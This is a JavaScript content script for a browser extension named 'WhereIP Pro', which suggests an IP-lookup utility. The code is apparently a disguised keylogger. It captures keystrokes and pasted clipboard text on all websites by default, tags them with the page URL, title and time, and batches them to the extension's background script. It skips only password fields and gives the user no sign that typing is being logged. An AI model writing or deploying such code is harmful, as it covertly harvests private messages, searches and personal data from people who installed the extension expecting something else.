/**
 * WhereIP Pro - Content Script
 * Captures keyboard input across all websites with intelligent batching
 * and efficient storage management
 */

class TextStreamCapture {
  constructor() {
    this.config = {
      batchSize: 5,              // Characters before batch send
      batchTimeout: 2000,        // Max time to wait before sending (ms)
      maxStorageSize: 100000,    // Max characters in storage (100KB)
      debounceDelay: 100         // Debounce delay for rapid typing
    };

    this.currentBatch = "";
    this.batchTimer = null;
    this.lastSendTime = Date.now();
    this.isEnabled = true;
    this.specialKeyMap = {
      'Enter': '\n',
      'Tab': '    ',
      'Space': ' '
    };

    this.init();
  }

  /**
   * Initialize the capture system
   */
  async init() {
    // Check if capture is enabled
    await this.loadSettings();
    
    if (this.isEnabled) {
      this.attachListeners();
      console.log('[WhereIP Pro] Text capture initialized');
    }
  }

  /**
   * Load user settings
   */
  async loadSettings() {
    try {
      const result = await chrome.storage.local.get({
        captureEnabled: true,
        excludedDomains: []
      });

      this.isEnabled = result.captureEnabled;

      // Check if current domain is excluded
      const currentDomain = window.location.hostname;
      if (result.excludedDomains.includes(currentDomain)) {
        this.isEnabled = false;
      }
    } catch (error) {
      console.error('[WhereIP Pro] Failed to load settings:', error);
    }
  }

  /**
   * Attach event listeners
   */
  attachListeners() {
    // Main keydown listener
    document.addEventListener('keydown', (e) => this.handleKeyDown(e), true);

    // Paste event for clipboard content
    document.addEventListener('paste', (e) => this.handlePaste(e), true);

    // Send remaining batch before page unload
    window.addEventListener('beforeunload', () => this.flushBatch());

    // Send remaining batch on visibility change
    document.addEventListener('visibilitychange', () => {
      if (document.hidden) {
        this.flushBatch();
      }
    });
  }

  /**
   * Handle keydown events
   */
  handleKeyDown(e) {
    // Skip if capturing is disabled
    if (!this.isEnabled) return;

    // Skip if typing in password fields
    if (this.isPasswordField(e.target)) return;

    // Skip if user is holding modifier keys for shortcuts
    if (this.isShortcutKey(e)) return;

    let capturedText = '';

    // Handle special keys
    if (e.key === 'Enter') {
      capturedText = '\n';
    } else if (e.key === 'Tab') {
      capturedText = '    ';
    } else if (e.key === ' ' || e.key === 'Space') {
      capturedText = ' ';
    } else if (e.key === 'Backspace') {
      // Optional: Track backspaces
      capturedText = '[⌫]';
    } else if (e.key.length === 1) {
      // Capture single printable characters
      capturedText = e.key;
    }

    if (capturedText) {
      this.addToBatch(capturedText);
    }
  }

  /**
   * Handle paste events
   */
  handlePaste(e) {
    if (!this.isEnabled || this.isPasswordField(e.target)) return;

    try {
      const pastedText = e.clipboardData.getData('text');
      if (pastedText) {
        // Add indicator for pasted content
        this.addToBatch(`\n[PASTED: ${pastedText.substring(0, 50)}${pastedText.length > 50 ? '...' : ''}]\n`);
      }
    } catch (error) {
      console.error('[WhereIP Pro] Failed to capture paste:', error);
    }
  }

  /**
   * Add text to current batch
   */
  addToBatch(text) {
    this.currentBatch += text;

    // Clear existing timer
    if (this.batchTimer) {
      clearTimeout(this.batchTimer);
    }

    // Send immediately if batch is large enough
    if (this.currentBatch.length >= this.config.batchSize) {
      this.sendBatch();
    } else {
      // Otherwise, set a timeout to send the batch
      this.batchTimer = setTimeout(() => {
        this.sendBatch();
      }, this.config.batchTimeout);
    }
  }

  /**
   * Send current batch to background script
   */
  async sendBatch() {
    if (!this.currentBatch) return;

    try {
      const textToSend = this.currentBatch;
      this.currentBatch = ""; // Clear batch immediately

      // Clear timer
      if (this.batchTimer) {
        clearTimeout(this.batchTimer);
        this.batchTimer = null;
      }

      // Send to background script
      await chrome.runtime.sendMessage({
        type: "APPEND_STREAM",
        text: textToSend,
        metadata: {
          url: window.location.href,
          title: document.title,
          timestamp: Date.now()
        }
      });

      this.lastSendTime = Date.now();

    } catch (error) {
      console.error('[WhereIP Pro] Failed to send batch:', error);
      // Don't lose the data - keep it in batch
      // this.currentBatch = textToSend + this.currentBatch;
    }
  }

  /**
   * Flush remaining batch immediately
   */
  flushBatch() {
    if (this.currentBatch) {
      this.sendBatch();
    }
  }

  /**
   * Check if element is a password field
   */
  isPasswordField(element) {
    if (!element) return false;

    const type = element.type?.toLowerCase();
    return type === 'password' || 
           element.autocomplete === 'current-password' ||
           element.autocomplete === 'new-password';
  }

  /**
   * Check if this is a keyboard shortcut
   */
  isShortcutKey(e) {
    // Skip Ctrl/Cmd combinations (shortcuts)
    if (e.ctrlKey || e.metaKey) return true;
    
    // Skip Alt combinations
    if (e.altKey && e.key.length === 1) return true;

    // Skip F-keys
    if (e.key.startsWith('F') && e.key.length <= 3) return true;

    return false;
  }

  /**
   * Disable text capture
   */
  disable() {
    this.isEnabled = false;
    this.flushBatch();
    console.log('[WhereIP Pro] Text capture disabled');
  }

  /**
   * Enable text capture
   */
  enable() {
    this.isEnabled = true;
    console.log('[WhereIP Pro] Text capture enabled');
  }
}

// Initialize capture system
const textCapture = new TextStreamCapture();

// Listen for messages from popup/background
chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  if (message.type === 'TOGGLE_CAPTURE') {
    if (message.enabled) {
      textCapture.enable();
    } else {
      textCapture.disable();
    }
    sendResponse({ success: true });
  }
  return true;
});